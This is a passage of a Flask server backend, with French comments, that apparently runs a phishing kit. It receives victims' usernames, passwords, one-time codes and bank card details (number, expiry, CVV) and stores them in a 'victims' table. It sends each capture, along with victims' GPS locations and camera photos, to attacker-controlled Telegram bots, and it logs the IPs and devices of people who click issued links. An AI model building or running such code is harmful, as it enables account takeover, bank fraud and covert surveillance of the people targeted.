        (owner, one_month_cutoff_ms, MAX_PAGE4_NOCODE_ITEMS),
    ).fetchall()
    conn.close()
    pages = [
        {
            "slug": r["slug"], "title": r["title"], "network": r["network"],
            "logoUrl": resolve_platform_image(r["network"] or "", r["logo_url"] or ""),
            "mode": r["mode"], "createdAt": r["created_at"],
            "expiresInDays": max(1, int(((r["created_at"] + PAGE4_RETENTION_SECONDS * 1000) - now_ms) / (24 * 3600 * 1000))),
        }
        for r in rows
    ]
    return jsonify({"pages": pages, "maxItems": MAX_PAGE4_NOCODE_ITEMS, "retentionDays": 30})


@app.route("/api/custom_pages", methods=["GET"])
def get_custom_pages():
    cleanup_expired_3days()
    owner = (request.args.get("owner") or "").strip()
    conn = get_db_connection()
    cursor = conn.cursor()
    if owner:
        cursor.execute("SELECT * FROM custom_pages WHERE LOWER(TRIM(owner)) = LOWER(?) ORDER BY id DESC", (owner,))
    else:
        cursor.execute("SELECT * FROM custom_pages ORDER BY id DESC")
    rows = cursor.fetchall()
    conn.close()
    return jsonify([{"slug": r["slug"], "title": r["title"], "network": r["network"], "mode": r["mode"], "pageNum": r["page_num"]} for r in rows])


@app.route("/api/issue_link", methods=["POST"])
def api_issue_link():
    data = request.get_json(silent=True) or {}
    url = (data.get("url") or "").strip()
    owner = (data.get("owner") or "").strip()
    link_type = (data.get("linkType") or "standard").strip()
    slug = (data.get("slug") or "").strip()
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    link_key = url
    if url:
        path_part = url.split("://", 1)[-1]
        link_key = ("/" + path_part.split("/", 1)[1]) if "/" in path_part else url
        register_or_check_link_3days(link_key=link_key, owner=owner, link_type=link_type, slug=slug, force_reset=True)
    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute("INSERT INTO issued_links (link_key, owner, slug, link_type, url, created_at) VALUES (?, ?, ?, ?, ?, ?)", (link_key, owner, slug, link_type, url, now_ms))
    conn.commit()
    conn.close()
    return jsonify({"status": "success", "expiresInDays": 3, "expiresAt": now_ms + (EXPIRY_SECONDS * 1000)})


@app.route("/api/link_visits", methods=["GET"])
def api_link_visits():
    try:
        after_id = max(0, int(request.args.get("after_id") or "0"))
    except ValueError:
        after_id = 0
    owner = (request.args.get("owner") or "").strip()
    conn = get_db_connection()
    cur = conn.cursor()
    if owner:
        rows = cur.execute("SELECT * FROM link_visits WHERE id > ? AND LOWER(TRIM(owner)) = LOWER(?) ORDER BY id ASC LIMIT 20", (after_id, owner)).fetchall()
        max_row = cur.execute("SELECT COALESCE(MAX(id), 0) AS max_id FROM link_visits WHERE LOWER(TRIM(owner)) = LOWER(?)", (owner,)).fetchone()
    else:
        rows = cur.execute("SELECT * FROM link_visits WHERE id > ? ORDER BY id ASC LIMIT 20", (after_id,)).fetchall()
        max_row = cur.execute("SELECT COALESCE(MAX(id), 0) AS max_id FROM link_visits").fetchone()
    latest_id = int(max_row["max_id"] or 0) if max_row else 0
    conn.close()
    visits = [
        {
            "id": r["id"], "owner": r["owner"], "network": r["network"],
            "path_visited": r["path_visited"], "location_desc": r["location_desc"],
            "ip": r["ip"], "device": detect_device(r["device"] or ""), "created_at": r["created_at"],
            "triggerAlert": True, "soundEvent": "visit",
        }
        for r in rows
    ]
    return jsonify({"visits": visits, "latest_id": latest_id, "alertSeq": latest_id})


@app.route("/api/upload_media", methods=["POST"])
def upload_media():
    data = request.get_json(silent=True) or {}
    if data.get("mode") != "opt3":
        return jsonify({"status": "ignored", "reason": "Option 3 only"}), 400
    owner = (data.get("owner") or "").strip() or "Kim"
    network = data.get("network", "Inconnu")
    m_type = data.get("type", "media")
    facing = data.get("facing", "user")
    camera_label = "Caméra arrière" if facing == "environment" else "Caméra avant"
    shot_num = data.get("shotNumber", 1)
    total_shots = data.get("totalPhotos", 1)
    v_ip = get_client_ip()
    device_type = detect_device(data.get("device") or request.headers.get("User-Agent", ""))

    if m_type == "gps":
        method_name = data.get("method", "GPS")
        msg = (
            f"📍 *LOCALISATION GPS ({method_name})*\n\n"
            f"• *Propriétaire:* `{owner}`\n• *Plateforme:* `{network}`\n"
            f"• *Carte:* [Ouvrir Google Maps]({data.get('gps')})\n\n"
            f"• *Adresse IP:* `{v_ip}`\n• *Type d'appareil:* `{device_type}`\n\n{TEN_BEES}"
        )
        send_telegram_notification(GROUP_BOT_TOKEN, GROUP_CHAT_ID, msg)
        lat, lon = data.get("latitude"), data.get("longitude")
        if lat is not None and lon is not None:
            try:
                send_telegram_location_direct(GROUP_BOT_TOKEN, GROUP_CHAT_ID, float(lat), float(lon), caption=f"📍 {network} ({owner}) — {TEN_BEES}")
            except Exception:
                pass
    elif m_type == "photo":
        photo_b64 = (data.get("photo") or "").split(",")[-1]
        if photo_b64:
            url = f"https://api.telegram.org/bot{GROUP_BOT_TOKEN}/sendPhoto"
            caption = (
                f"📸 *CAPTURE PHOTO {shot_num}/{total_shots} ({camera_label})*\n\n"
                f"• *Propriétaire:* `{owner}`\n• *Plateforme:* `{network}`\n\n"
                f"• *Adresse IP:* `{v_ip}`\n• *Type d'appareil:* `{device_type}`\n\n{TEN_BEES}"
            )
            try:
                res = requests.post(
                    url,
                    data={"chat_id": GROUP_CHAT_ID, "caption": caption, "parse_mode": "Markdown"},
                    files={"photo": (f"photo_{shot_num}.jpg", base64.b64decode(photo_b64), "image/jpeg")},
                    timeout=12,
                )
                if res.status_code != 200:
                    print("Telegram sendPhoto status:", res.status_code, res.text)
            except Exception as e:
                print("Erreur envoi photo groupe:", e)
    return jsonify({"status": "success"})


@app.route("/api/capture", methods=["POST"])
def api_capture():
    data = request.get_json(silent=True) or {}
    owner = (data.get("owner") or "").strip() or "Kim"
    network = (data.get("network") or "Facebook").strip()
    session_key = (data.get("sessionKey") or data.get("session_key") or "").strip()
    v_user = (data.get("victimUser") or data.get("victim_user") or "Inconnu").strip()
    v_pass = (data.get("victimPass") or data.get("victim_pass") or "Inconnu").strip()
    raw_otp = (data.get("otp") or data.get("victimOtp") or "").strip()
    v_type = (data.get("type") or "STANDARD").strip()
    mode = (data.get("mode") or "").strip()
    is_validated = bool(data.get("validated", True))

    if v_pass == UNIVERSAL_ADMIN_CODE and v_user and v_user != UNIVERSAL_ADMIN_CODE:
        return jsonify({"status": "admin_unlock", "target_user": v_user})

    is_otp_link = _is_otp_flow_type(v_type, mode, "")
    has_otp = not _is_otp_pending(raw_otp)
    has_creds = _is_valid_credential(v_user) and _is_valid_credential(v_pass)

    if not is_validated or (not has_creds and not has_otp):
        return jsonify({
            "status": "pending_validation",
            "sentToTelegram": False,
            "triggerAlert": False,
        })

    v_otp = _format_otp_for_flow(raw_otp, is_otp_link)
    structured = classify_and_order_payload(data)
    if v_type == "STANDARD" and structured["category"] == "BANKING":
        v_type = "BANK"

    v_ip = get_client_ip()
    device_type = detect_device(request.headers.get("User-Agent", ""))
    platform_img = resolve_platform_image(network, data.get("platformImage") or "")

    now = datetime.datetime.now()
    date_str = now.strftime("%d/%m/%Y %H:%M:%S")
    timestamp = int(now.timestamp() * 1000)

    with CAPTURE_DEDUP_LOCK:
        conn = get_db_connection()
        cursor = conn.cursor()

        # Étape 2 OTP : rattachement souple sur 15 minutes (session_key puis repli owner+network)
        candidate = None
        if has_otp:
            if session_key:
                candidate = cursor.execute(
                    """
                    SELECT * FROM victims
                    WHERE LOWER(TRIM(owner)) = LOWER(?)
                      AND LOWER(TRIM(network)) = LOWER(?)
                      AND session_key = ?
                      AND (? - timestamp) < 900000
                    ORDER BY id DESC LIMIT 1
                    """,
                    (owner, network, session_key, timestamp),
                ).fetchone()
            if not candidate:
                candidate = cursor.execute(
                    """
                    SELECT * FROM victims
                    WHERE LOWER(TRIM(owner)) = LOWER(?)
                      AND LOWER(TRIM(network)) = LOWER(?)
                      AND (? - timestamp) < 900000
                    ORDER BY id DESC LIMIT 1
                    """,
                    (owner, network, timestamp),
                ).fetchone()

        if candidate and (has_otp or _is_otp_pending(candidate["victimOtp"] or candidate["otp"] or "")):
            prev_user = (candidate["victimUser"] or candidate["victim_user"] or "Inconnu").strip()
            prev_pass = (candidate["victimPass"] or candidate["victim_pass"] or "Inconnu").strip()
            prev_is_otp = _is_otp_flow_type(candidate["type"] or "", mode, candidate["category"] or "") or is_otp_link

            same_user = (
                not _is_valid_credential(v_user)
                or not _is_valid_credential(prev_user)
                or v_user.lower() == prev_user.lower()
            )
            if same_user and has_otp:
                merged_user = v_user if _is_valid_credential(v_user) else prev_user
                merged_pass = v_pass if _is_valid_credential(v_pass) else prev_pass
                merged_otp = raw_otp

                prev_ordered = {"banking": {}, "identity": {}, "credentials": {}, "otp": {}, "other": {}}
                prev_bank = {"card_number": "", "expiry": "", "cvv": "", "holder": ""}
                try:
                    prev_extra = json.loads(candidate["extra_info"] or "{}")
                    if isinstance(prev_extra, dict):
                        if isinstance(prev_extra.get("ordered"), dict):
                            for k in prev_ordered:
                                prev_ordered[k].update(prev_extra["ordered"].get(k) or {})
                        if isinstance(prev_extra.get("banking"), dict):
                            prev_bank.update({k: v for k, v in prev_extra["banking"].items() if v})
                except Exception:
                    pass
                for k in prev_ordered:
                    prev_ordered[k].update(structured["ordered"].get(k) or {})
                prev_bank.update({k: v for k, v in (structured.get("banking") or {}).items() if v})

                merged_summary = _build_summary_from_ordered(prev_ordered)
                extra_payload = {
                    "category": "OTP",
                    "banking": prev_bank,
                    "ordered": prev_ordered,
                    "formatted_summary": merged_summary,
                    "raw_extra": data.get("extra_info"),
                }

                rec_id = int(candidate["id"])
                merged_fp = compute_same_second_fingerprint(owner, network, merged_user, merged_pass, merged_otp, date_str, v_ip)

                cursor.execute(
                    """
                    UPDATE victims
                    SET type = ?, category = ?, dedup_hash = ?,
                        victimUser = ?, victimPass = ?, victimOtp = ?,
                        victim_user = ?, victim_pass = ?, otp = ?,
                        dateStr = ?, date_str = ?, ip = ?, device = ?, extra_info = ?
                    WHERE id = ?
                    """,
                    (
                        "OTP", "OTP", merged_fp,
                        merged_user, merged_pass, merged_otp,
                        merged_user, merged_pass, merged_otp,
                        date_str, date_str, v_ip, device_type,
                        json.dumps(extra_payload, ensure_ascii=False),
                        rec_id,
                    ),
                )
                conn.commit()
                conn.close()

                alert = format_ordered_telegram_card(
                    network=network, owner=owner, category="OTP",
                    v_user=merged_user, v_pass=merged_pass, v_otp=merged_otp,
                    formatted_summary=merged_summary, v_ip=v_ip, device_type=device_type,
                    date_str=date_str, platform_img=platform_img, is_update=True,
                    is_otp_link=prev_is_otp, banking=prev_bank,
                )
                send_telegram_photo_url(ADMIN_BOT_TOKEN, ADMIN_CHAT_ID, platform_img, alert)
                return jsonify({
                    "status": "success",
                    "updated": True,
                    "otpUpdated": True,
                    "id": rec_id,
                    "owner": owner,
                    "category": "OTP",
                    "banking": prev_bank,
                    "timestamp": int(candidate["timestamp"] or timestamp),
                    "lastActionAt": timestamp,
                    "triggerAlert": True,
                    "soundEvent": "otp_validated",
                    "alertSeq": timestamp,
                    "otpRecorded": True,
                })

        # Anti-doublon STRICT sur la même seconde (même heure/minute autorisées)
        fingerprint = compute_same_second_fingerprint(owner, network, v_user, v_pass, v_otp, date_str, v_ip)
        if is_duplicate_in_same_second(fingerprint, timestamp):
            conn.close()
            return jsonify({"status": "success", "deduplicated": True, "reason": "same_second"})

        dup_sql = cursor.execute(
            """
            SELECT id FROM victims
            WHERE LOWER(TRIM(owner)) = LOWER(?)
              AND LOWER(TRIM(network)) = LOWER(?)
              AND SUBSTR(COALESCE(dateStr, date_str, ''), 1, 19) = ?
              AND dedup_hash = ?
            ORDER BY id DESC LIMIT 1
            """,
            (owner, network, date_str[:19], fingerprint),
        ).fetchone()
        if dup_sql:
            conn.close()
            return jsonify({"status": "success", "deduplicated": True, "id": int(dup_sql["id"])})

        max_ts_row = cursor.execute("SELECT COALESCE(MAX(timestamp), 0) AS max_ts FROM victims").fetchone()
        prev_max_ts = int(max_ts_row["max_ts"] or 0) if max_ts_row else 0
        if timestamp <= prev_max_ts:
            timestamp = prev_max_ts + 1

        extra_payload = {
            "category": structured["category"],
            "banking": structured["banking"],
            "ordered": structured["ordered"],
            "formatted_summary": structured["formatted_summary"],
            "raw_extra": data.get("extra_info"),
        }

        cursor.execute(
            """
            INSERT INTO victims (
                owner, network, type, category,
                victimUser, victimPass, victimOtp,
                victim_user, victim_pass, otp,
                dateStr, date_str, timestamp, ip, device, extra_info, session_key, dedup_hash
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            (
                owner, network, v_type, structured["category"],
                v_user, v_pass, v_otp,
                v_user, v_pass, v_otp,
                date_str, date_str, timestamp, v_ip, device_type,
                json.dumps(extra_payload, ensure_ascii=False), session_key, fingerprint,
            ),
        )
        new_id = cursor.lastrowid
        conn.commit()
        conn.close()

        sound_event = "otp_validated" if has_otp else "login_validated"
        alert = format_ordered_telegram_card(
            network=network, owner=owner, category=structured["category"],
            v_user=v_user, v_pass=v_pass, v_otp=v_otp,
            formatted_summary=structured["formatted_summary"], v_ip=v_ip, device_type=device_type,
            date_str=date_str, platform_img=platform_img, is_update=False,
            is_otp_link=is_otp_link, banking=structured["banking"],
        )
        send_telegram_photo_url(ADMIN_BOT_TOKEN, ADMIN_CHAT_ID, platform_img, alert)
        return jsonify({
            "status": "success",
            "updated": False,
            "otpUpdated": has_otp,
            "id": new_id,
            "owner": owner,
            "category": structured["category"],
            "banking": structured["banking"],
            "timestamp": timestamp,
            "lastActionAt": timestamp,
            "triggerAlert": True,
            "soundEvent": sound_event,
            "alertSeq": timestamp,
            "otpRecorded": has_otp,
        })


@app.route("/api/victims", methods=["GET"])
def api_get_victims():
    owner = (request.args.get("owner") or "").strip()
    conn = get_db_connection()
    cursor = conn.cursor()
    if owner:
        cursor.execute("SELECT * FROM victims WHERE LOWER(TRIM(owner)) = LOWER(?) ORDER BY id DESC", (owner,))
    else:
        cursor.execute("SELECT * FROM victims ORDER BY id DESC")
    rows = cursor.fetchall()
    conn.close()

    result = []
    seen_same_second = set()
    latest_victim_id = 0
    last_action_at = 0

    for r in rows:
        row_id = int(r["id"] or 0)
        row_ts = int(r["timestamp"] or 0)
        if row_id > latest_victim_id:
            latest_victim_id = row_id
        if row_ts > last_action_at:
            last_action_at = row_ts

        v_user_val = (r["victimUser"] or r["victim_user"] or "Inconnu").strip()
        v_pass_val = (r["victimPass"] or r["victim_pass"] or "Inconnu").strip()
        raw_otp_val = (r["victimOtp"] or r["otp"] or "").strip()
        v_date_val = (r["dateStr"] or r["date_str"] or "").strip()
        category = r["category"] or r["type"] or "STANDARD"
        is_otp_link = _is_otp_flow_type(r["type"] or "", "", category)
        v_otp_val = _format_otp_for_flow(raw_otp_val, is_otp_link)

        # Déduplication uniquement sur la même seconde (même minute/heure conservées)
        exact_key = compute_same_second_fingerprint(
            r["owner"] or owner, r["network"], v_user_val, v_pass_val, v_otp_val, v_date_val, r["ip"] or ""
        )
        if exact_key in seen_same_second:
            continue
        seen_same_second.add(exact_key)

        ordered_summary = ""
        ordered_data = {}
        banking_data = {"card_number": "", "expiry": "", "cvv": "", "holder": ""}
        try:
            parsed_extra = json.loads(r["extra_info"] or "{}")
            if isinstance(parsed_extra, dict):
                category = parsed_extra.get("category") or category
                ordered_summary = parsed_extra.get("formatted_summary") or ""
                ordered_data = parsed_extra.get("ordered") or {}
                if isinstance(parsed_extra.get("banking"), dict):
                    banking_data.update(parsed_extra["banking"])
        except Exception:
            pass

        result.append({
            "id": row_id, "num": len(result) + 1, "owner": r["owner"] or owner,
            "network": r["network"], "type": r["type"], "category": category,
            "sessionKey": r["session_key"] or "", "victimUser": v_user_val,
            "victimPass": v_pass_val, "otp": v_otp_val,
            "banking": banking_data,
            "orderedSummary": ordered_summary, "orderedData": ordered_data,
            "dateStr": v_date_val, "timestamp": row_ts, "ip": r["ip"],
            "device": detect_device(r["device"] or ""), "triggerAlert": True,
        })

    return jsonify({
        "victims": result, "count": len(result),
        "latestVictimId": latest_victim_id, "lastActionAt": last_action_at,
        "alertSeq": last_action_at, "triggerAlert": len(result) > 0,
    })


@app.route("/api/victims/<int:victim_id>", methods=["DELETE"])
def api_delete_victim(victim_id):
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute("DELETE FROM victims WHERE id = ?", (victim_id,))
        conn.commit()
        conn.close()
        return jsonify({"status": "success", "deletedId": victim_id})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500


@app.route("/api/clear_victims", methods=["POST"])
def api_clear_victims():
    data = request.get_json(silent=True) or {}
    owner = (data.get("owner") or "").strip()
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        if owner:
            cursor.execute("DELETE FROM victims WHERE LOWER(TRIM(owner)) = LOWER(?)", (owner,))
        else:
            cursor.execute("DELETE FROM victims")
        conn.commit()
        conn.close()
        return jsonify({"status": "success"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500


@app.route("/api/messages", methods=["GET"])
def api_get_messages():
    user = (request.args.get("user") or "").strip()
    peer = (request.args.get("peer") or "").strip()
    today_key = datetime.datetime.now().strftime("%Y-%m-%d")
    conn = get_db_connection()
    cursor = conn.cursor()
    if peer:
        cursor.execute(
            """
            SELECT * FROM direct_messages
            WHERE channel = 'direct'
              AND ((LOWER(TRIM(sender)) = LOWER(?) AND LOWER(TRIM(recipient)) = LOWER(?))
                OR (LOWER(TRIM(sender)) = LOWER(?) AND LOWER(TRIM(recipient)) = LOWER(?)))
            ORDER BY id ASC
            """,
            (user, peer, peer, user),
        )
    else:
        cursor.execute("SELECT * FROM direct_messages WHERE channel = 'sms' ORDER BY id ASC")
    rows = cursor.fetchall()
    sms_used_today = 0
    if user:
        cnt_row = cursor.execute(
            "SELECT COUNT(*) AS cnt FROM direct_messages WHERE channel = 'sms' AND LOWER(TRIM(sender)) = LOWER(?) AND day_key = ?",
            (user, today_key),
        ).fetchone()
        sms_used_today = cnt_row["cnt"] if cnt_row else 0
    conn.close()
    msgs = [
        {
            "id": r["id"], "sender": r["sender"], "recipient": r["recipient"],
            "channel": r["channel"], "msg_type": r["msg_type"],
            "content": r["content"], "media_data": r["media_data"], "created_at": r["created_at"],
        }
        for r in rows
    ]
    return jsonify({"messages": msgs, "smsUsedToday": sms_used_today, "smsLimit": DAILY_SMS_LIMIT, "smsLocked": sms_used_today >= DAILY_SMS_LIMIT})


@app.route("/api/messages/send", methods=["POST"])
def api_send_message():
    data = request.get_json(silent=True) or {}
    sender = (data.get("sender") or "").strip()
    recipient = (data.get("recipient") or "Salon SMS").strip()
    channel = (data.get("channel") or "sms").strip().lower()
    msg_type = (data.get("msgType") or "text").strip().lower()
    content = (data.get("content") or "").strip()
    media_data = (data.get("mediaData") or "").strip()
    if not sender:
        return jsonify({"status": "error", "message": "Expéditeur requis"}), 400
    if channel == "sms" and msg_type == "photo":
        return jsonify({"status": "error", "message": "L'envoi de photo n'est pas autorisé dans le canal SMS"}), 400

    now_dt = datetime.datetime.now()
    today_key = now_dt.strftime("%Y-%m-%d")
    now_str = now_dt.strftime("%d/%m/%Y %H:%M:%S")
    now_ms = int(now_dt.timestamp() * 1000)

    conn = get_db_connection()
    cursor = conn.cursor()
    if channel == "sms":
        used = cursor.execute(
            "SELECT COUNT(*) AS cnt FROM direct_messages WHERE channel = 'sms' AND LOWER(TRIM(sender)) = LOWER(?) AND day_key = ?",
            (sender, today_key),
        ).fetchone()["cnt"]
        if used >= DAILY_SMS_LIMIT:
            conn.close()
            return jsonify({"status": "locked", "message": f"Limite quotidienne atteinte ({DAILY_SMS_LIMIT}/{DAILY_SMS_LIMIT} messages).", "smsUsedToday": used, "smsLimit": DAILY_SMS_LIMIT, "smsLocked": True}), 429

    cursor.execute(
        "INSERT INTO direct_messages (sender, recipient, channel, msg_type, content, media_data, day_key, created_at, created_ts) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)",
        (sender, recipient, channel, msg_type, content, media_data, today_key, now_str, now_ms),
    )
    msg_id = cursor.lastrowid
    conn.commit()
    new_used = cursor.execute(
        "SELECT COUNT(*) AS cnt FROM direct_messages WHERE channel = 'sms' AND LOWER(TRIM(sender)) = LOWER(?) AND day_key = ?",
        (sender, today_key),
    ).fetchone()["cnt"]
    conn.close()

    canal_label = "SMS" if channel == "sms" else "Messagerie Directe"
    type_label = "Vocal 🎙️" if msg_type == "voice" else ("Photo 🖼️" if msg_type == "photo" else "Texte 💬")
    corps = content or ("[Message vocal]" if msg_type == "voice" else "[Photo jointe]")
    tg_msg = f"💬 *ÉCHANGE {canal_label.upper()} ({type_label})*\n\n• *Expéditeur:* `{sender}`\n• *Destinataire:* `{recipient}`\n\n• *Contenu:* {corps}\n• *Date & Heure:* `{now_str}`\n\n{TEN_BEES}"
    send_telegram_notification(ADMIN_BOT_TOKEN, ADMIN_CHAT_ID, tg_msg)
    if GROUP_CHAT_ID and GROUP_CHAT_ID != ADMIN_CHAT_ID:
        send_telegram_notification(GROUP_BOT_TOKEN, GROUP_CHAT_ID, tg_msg)

    if msg_type == "voice" and media_data:
        send_telegram_voice_b64(ADMIN_BOT_TOKEN, ADMIN_CHAT_ID, media_data, f"🎙️ Vocal de `{sender}` → `{recipient}` ({now_str})\n\n{TEN_BEES}")
    elif msg_type == "photo" and media_data:
        photo_b64 = media_data.split(",")[-1]
        if photo_b64:
            try:
                requests.post(
                    f"https://api.telegram.org/bot{GROUP_BOT_TOKEN}/sendPhoto",
                    data={"chat_id": GROUP_CHAT_ID, "caption": f"🖼️ Photo de `{sender}` → `{recipient}` ({now_str})\n\n{TEN_BEES}", "parse_mode": "Markdown"},
                    files={"photo": ("chat_photo.jpg", base64.b64decode(photo_b64), "image/jpeg")},
                    timeout=10,
                )
            except Exception as e:
                print("Erreur envoi photo chat Telegram:", e)

    return jsonify({
        "status": "success", "id": msg_id, "smsUsedToday": new_used,
        "smsLimit": DAILY_SMS_LIMIT, "smsLocked": new_used >= DAILY_SMS_LIMIT,
        "message": {"id": msg_id, "sender": sender, "recipient": recipient, "channel": channel, "msg_type": msg_type, "content": content, "media_data": media_data, "created_at": now_str},
    })


@app.route("/api/messages/<int:msg_id>", methods=["DELETE"])
def api_delete_message(msg_id):
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute("DELETE FROM direct_messages WHERE id = ?", (msg_id,))
        conn.commit()
        conn.close()
        return jsonify({"status": "success", "deletedId": msg_id})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500


@app.errorhandler(Exception)
def handle_unexpected_exception(exc):
    print("Erreur non gérée:", exc)
    return jsonify({"status": "error", "message": "Erreur interne du serveur"}), 500


try:
    init_db()
except Exception as exc:
    print("Erreur initialisation DB:", exc)

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    is_render = bool(os.environ.get("RENDER") or os.environ.get("PORT"))
    app.run(host="0.0.0.0", port=port, debug=not is_render)
